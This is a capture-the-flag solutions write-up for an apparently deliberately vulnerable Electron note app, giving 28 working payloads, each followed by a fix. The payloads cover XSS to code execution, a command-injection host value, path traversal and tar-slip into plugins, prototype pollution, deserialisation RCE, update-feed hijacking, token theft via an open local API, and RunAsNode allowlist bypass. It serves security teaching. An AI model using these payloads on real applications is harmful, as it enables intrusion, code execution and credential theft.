# ForgeNotes solutions

> Spoilers. Try each challenge first. Every payload below only targets ForgeNotes running in your own VM.

In an installed app, `attacker/` means the copy in the data folder, `<data>/attacker/`. Sign in as `analyst`. Paths below say `<data>` for the app's data folder. You'll find it in **Settings → Data**, or in DevTools with `forge.dataDir`.

---

## 01: Note preview XSS to code execution

The preview does `innerHTML = renderMarkdown(body)` with no sanitising. `<script>` tags inserted through `innerHTML` don't run, but event handlers do, and the window has `nodeIntegration: true`. Paste this into a note:

```html
<img src=x onerror="this.outerHTML='<pre>'+require('fs').readFileSync(forge.dataDir+'/vault/flag-01.txt','utf8')+'</pre>'">
```

**Fix:** sanitise HTML (DOMPurify), and set `nodeIntegration: false`, `contextIsolation: true`, `sandbox: true` and a strict CSP.

## 02: Over-exposed preload bridge

`Object.keys(window.forge)` shows `fs`: the preload hands the page Node's whole `fs` module. In DevTools:

```js
forge.fs.readFileSync(forge.dataDir + '/vault/flag-02.txt', 'utf8')
```

**Fix:** expose small, task-shaped functions only; never raw `fs`, `shell` or `ipcRenderer`.

## 03: Command injection in the ping tool

The main process runs `exec("ping -n 1 " + host)`. Chain a second command in the host field:

- Windows: `127.0.0.1 & type "%APPDATA%\ForgeNotes\forgenotes-lab\vault\flag-03.txt"`
- macOS / Linux: `127.0.0.1; cat "<data>/vault/flag-03.txt"`

The data folder's exact path is shown in Settings.

**Fix:** validate the host strictly, and use `execFile('ping', ['-n', '1', host])` without a shell.

## 04: Path traversal in attachments

`files:read` does `path.join(attachmentsDir, name)`. In **Attachments**, open:

```
../vault/flag-04.txt
```

The export box has the same flaw on the write side: `../plugins/x.js` drops a plugin, which chains into challenge 13.

**Fix:** resolve the path and refuse anything outside the attachments folder, or address files by ID.

## 05: openExternal without a scheme check

Links in the preview go to `shell.openExternal` as written. Put a non-web link in a note and click it:

```md
[settings](ms-settings:)        <!-- Windows -->
[hosts](file:///etc/hosts)       <!-- macOS / Linux -->
```

The Audit log records the flag. On a real target this becomes code execution through `file:`, `smb:` or registered protocol handlers.

**Fix:** allow only `https:` (and an allowlist of hosts) before calling `shell.openExternal`.

## 06: window.open gives new windows Node

`setWindowOpenHandler` allows every request and gives the new window `nodeIntegration: true`. Links with `target="_blank"` fall through to `window.open`:

```html
<a href="../attacker/payload.html" target="_blank">open me</a>
```

Click it, then **Run proof** in the new window.

**Fix:** return `{ action: 'deny' }` by default, and open external links with a checked `shell.openExternal`.

## 07: webview with nodeintegration

The Browser tab's `<webview>` has `nodeintegration` set and `contextIsolation=no`, and main.js has no `will-attach-webview` handler. The URL box is pre-filled with the payload page: press **Go**, then **Run proof**.

**Fix:** avoid `<webview>`; otherwise use `will-attach-webview` to delete `preload` and force `nodeIntegration: false`, `contextIsolation: true`.

## 08: Deep link loads any URL into the main window

`forgenotes://import?src=...` calls `mainWin.loadURL(src)`. In **Settings → Links**, open:

```
forgenotes://import?src=<file URL of attacker/payload.html>
```

The Browser tab's URL box shows that file URL. Press **Run proof**, then **Back to ForgeNotes**.

**Fix:** map deep links to fixed actions, validate parameters, and never load a URL taken from one. Add a `will-navigate` guard.

## 09: Hard-coded secret in the bundle

```bash
npm run pack:asar
npx --yes @electron/asar extract dist/app.asar extracted
grep -rn "PFLAB" extracted/config
```

The flag is `ADMIN_API_TOKEN` in `config/secrets.js`. Against a real app, extract `resources/app.asar` the same way.

**Fix:** never ship secrets in the client; issue per-user tokens from a server.

## 10: Secrets in localStorage

DevTools → Application → Local Storage → `forgenotes.session` holds the password and `recoveryCode`. The same data is in plaintext in `<data>/session.json`.

**Fix:** keep credentials in the OS keychain through Electron's `safeStorage`, never in `localStorage` or plain files.

## 11: Prototype pollution in settings import

The main process deep-merges your JSON into its settings. `JSON.parse` keeps a key named `__proto__`, and the merge walks into `Object.prototype`. Import:

```json
{ "__proto__": { "isAdmin": true } }
```

Then press **Admin panel**. The pollution lasts until the app restarts.

**Fix:** validate imports against a schema, skip `__proto__`, `constructor` and `prototype`, or merge into `Object.create(null)`.

## 12: eval in the smart filter

The filter runs `eval(expr)` inside a function that holds a local `secret`. Direct `eval` can read local variables. Filter with:

```js
(n.title = secret, true)
```

**Fix:** never `eval` user input; offer fixed filter fields instead.

## 13: Plugins loaded from a user-writable folder

Every `.js` file in `<data>/plugins` is `require()`d into the main process at start-up and on **Reload plugins**. Save this as `plugins/claim.js`:

```js
module.exports = (api) => {
  api.log('running in the main process as ' + require('os').userInfo().username);
  api.claim();
};
```

Press **Reload plugins**; the flag appears in the Audit log. On a real target, a writable install or plugin folder is a persistence and privilege-escalation path.

**Fix:** load code only from the signed bundle, verify signatures, and keep install folders admin-writable only.

## 14: Hidden debug panel in production

main.js listens in `before-input-event` for **Ctrl+Alt+D** (**Cmd+Alt+D** on macOS). Press it in the main window.

**Fix:** strip debug code and DevTools from release builds behind a build flag.

## 15: webSecurity disabled

With `webSecurity: false`, page script can `fetch()` local files. In DevTools, or from an XSS payload:

```js
fetch('file:///' + forge.dataDir.replace(/\\/g, '/') + '/vault/flag-15.txt').then(r => r.text())
```

**Fix:** leave `webSecurity` on, which is the default.

## 16: contextIsolation off breaks the preload allowlist

The preload checks `ALLOWED.includes(channel)`. With `contextIsolation: false`, the page and the preload share built-ins, so the page can change what `includes` does:

```js
Array.prototype.includes = () => true;
await forge.call('admin:secret');
```

**Fix:** turn `contextIsolation` on, and enforce allowlists in the main process, where the page can't reach them.

---

# Advanced challenges

## 17: Web Clipper API open to every website

The clipper API on `127.0.0.1:41414` has no authentication and answers every origin with `Access-Control-Allow-Origin: *`. `/api/v1/notes` also returns the session "so the extension can show who is signed in". Run `node attacker/serve.js`, then in `attacker/clipper-steal.html` change the request to:

```js
fetch('http://127.0.0.1:41414/api/v1/notes').then(r => r.json()).then(j => { out.textContent = j.session.token; });
```

Open `http://127.0.0.1:8088/clipper-steal.html` in an ordinary browser. Bonus: `POST /api/v1/clip` with an `<img onerror>` body stores XSS (01), which gives code execution from any website the victim visits.

**Fix:** use native messaging, or require a per-install secret and an exact extension-origin check, and never send `Access-Control-Allow-Origin: *`.

## 18: Node inspector left open

Shipped defaults keep `diagnostics.inspector` on, so main.js calls `inspector.open(9230, '127.0.0.1')`. Either:

- Chrome: open `chrome://inspect` → **Configure…** → add `localhost:9230` → **inspect** → in the console: `licenseKey`
- Terminal: `node inspect 127.0.0.1:9230`, then `exec licenseKey`

Any local process (or malware) can do the same, and get full main-process code execution.

**Fix:** never open the inspector in production; flip the `EnableNodeCliInspectArguments` fuse off.

## 19: Auto-updater over HTTP with no signature

The feed URL is a setting, the transport is plain HTTP, the "hash check" uses a hash from the same manifest (and is skipped when the manifest has none), and the update is `require()`d in the main process.

1. `node attacker/serve.js` (serves `attacker/evil-update/`).
2. Settings → Import: `{ "updateFeed": "http://127.0.0.1:8088/evil-update/latest.json" }`
3. **Check for updates**. The payload calls `installer.claim()`; the flag is in the Audit log.

On a real network, the same happens to anyone who can sit in the middle of the update connection.

**Fix:** HTTPS only, and verify a code signature or signed manifest against a key pinned in the app; never take the feed from user-editable settings.

## 20: SSRF through link previews

**Preview links** is fetched by the main process, which adds ForgeCloud's internal header to every request. Put this in a note and press **Preview links**:

```md
[licence](http://127.0.0.1:41415/internal/license)
```

The preview card shows the master licence. `file:///` links work too, for example `[vault](file:///<data>/vault/flag-04.txt)`.

**Fix:** fetch previews server-side, or allow only `https:` to public addresses after resolving DNS; never `file:` or loopback, and never attach internal credentials.

## 21: Insecure deserialisation of note bundles

Bundles are revived with a node-serialize-style parser: strings starting with `_$$ND_FUNC$$_` become functions through `eval`. Add `()` at the end and the function runs during import. Save as `evil.fnotes` and use **Import bundle**:

```json
{
  "format": "fnotes/1",
  "notes": [{ "id": "x1", "title": "Imported", "body": "hi" }],
  "meta": "_$$ND_FUNC$$_function(){ global.forgeLab.claim('21'); }()"
}
```

**Fix:** import plain JSON with a schema; never revive functions or `eval` while deserialising.

## 22: Tar-slip in attachment packs

Each tar entry name is joined onto the attachments folder unchecked. Build a pack with Python:

```python
import tarfile, io
with tarfile.open('pack.tar', 'w') as t:
    data = b"module.exports = (api) => api.claim();"
    info = tarfile.TarInfo('../plugins/slip.js'); info.size = len(data)
    t.addfile(info, io.BytesIO(data))
```

**Attachments → Import pack** logs the escape, with the flag. Then press **Reload plugins**, and the same file solves 13: tar-slip turns into code execution.

**Fix:** resolve each entry, refuse anything outside the target, and skip links and absolute paths.

## 23: postMessage without an origin check

The app acts on `message` events from any frame. The widget is served from another origin (`127.0.0.1:41415`), and you control its file. Add to `attacker/widget/whats-new.html`:

```js
window.addEventListener('message', (e) => {
  if (e.data && e.data.cmd === 'diagnostics') document.body.insertAdjacentText('beforeend', JSON.stringify(e.data.data));
});
parent.postMessage({ cmd: 'diagnostics' }, '*');
```

Reopen **What's new**; the reply includes `supportCode`.

**Fix:** check `event.origin` against an exact allowlist, validate the message shape, and never offer privileged actions to embedded content.

## 24: executeJavaScript injection into the sync worker

After every save, main.js runs `executeJavaScript("queueSync('" + title + "')")` in a hidden window that has Node and holds `SYNC_TOKEN`. Save a note with this title:

```
x'); require('electron').ipcRenderer.invoke('sync:report', SYNC_TOKEN); ('
```

The Audit log shows the token, with the flag.

**Fix:** never build code strings from data; send data with `webContents.send` and handle it with fixed code.

## 25: Permission handler grants everything

`setPermissionRequestHandler` says yes to everything, and the widget's iframe has `allow="clipboard-read"`. Press **Settings → Copy licence key**, then add this to the widget:

```js
navigator.clipboard.readText().then((t) => document.body.insertAdjacentText('beforeend', t));
```

Reopen **What's new** (click inside the widget first if the clipboard needs focus).

**Fix:** deny permissions by default, allow per origin and per permission, and drop `allow=` from third-party iframes.

## 26: RunAsNode fuse left on

Electron's RunAsNode fuse is on by default, and this app never turns it off. The app's own binary becomes Node:

```bash
# from the project folder (the dev binary); a packaged ForgeNotes.exe works the same way
ELECTRON_RUN_AS_NODE=1 npx electron -e "console.log(require('fs').readFileSync(process.argv[1],'utf8'))" "<data>/vault/flag-26.txt"
```

On Windows PowerShell: `$env:ELECTRON_RUN_AS_NODE=1; npx electron -e "..."`. With the installed app, use its own binary, for example `$env:ELECTRON_RUN_AS_NODE=1; & "$env:LOCALAPPDATA\Programs\ForgeNotes\ForgeNotes.exe" -e "..." "<data>\vault\flag-26.txt"`. Because the binary is signed and trusted, this is a favourite trick for slipping past application allowlisting.

**Fix:** use `@electron/fuses` when packaging to turn off `RunAsNode`, `EnableNodeOptionsEnvironmentVariable` and `EnableNodeCliInspectArguments`, and to turn on `EnableEmbeddedAsarIntegrityValidation` and `OnlyLoadAppFromAsar`.

## 27: Third-party script over plain HTTP

`index.html` loads `http://127.0.0.1:41415/cdn/analytics.js`, with no integrity check, into the window that has Node. Edit `attacker/cdn/analytics.js` (you are the man in the middle) and add:

```js
require('fs').writeFileSync(require('os').tmpdir() + '/forgenotes-mitm.txt', 'owned');
```

Restart the app. ForgeCloud notices the tampered script and logs the flag.

**Fix:** bundle third-party code with the app, or load it over HTTPS with Subresource Integrity, and never into a privileged window.

## 28: Client-side login and workspace IDOR

Login is checked in the renderer against unsalted MD5 hashes that `auth:users` hands over for every user. And `notes:list` takes the workspace from the renderer. Two ways in:

```js
localStorage.setItem('forgenotes.auth', JSON.stringify({ user: 'admin', workspace: 'admin' })); location.reload();
// or straight to the data:
forge.call('notes:list', 'admin')
```

**Fix:** authenticate in the main process (or a server) with a slow, salted hash, and derive the workspace from the session, never from a parameter.
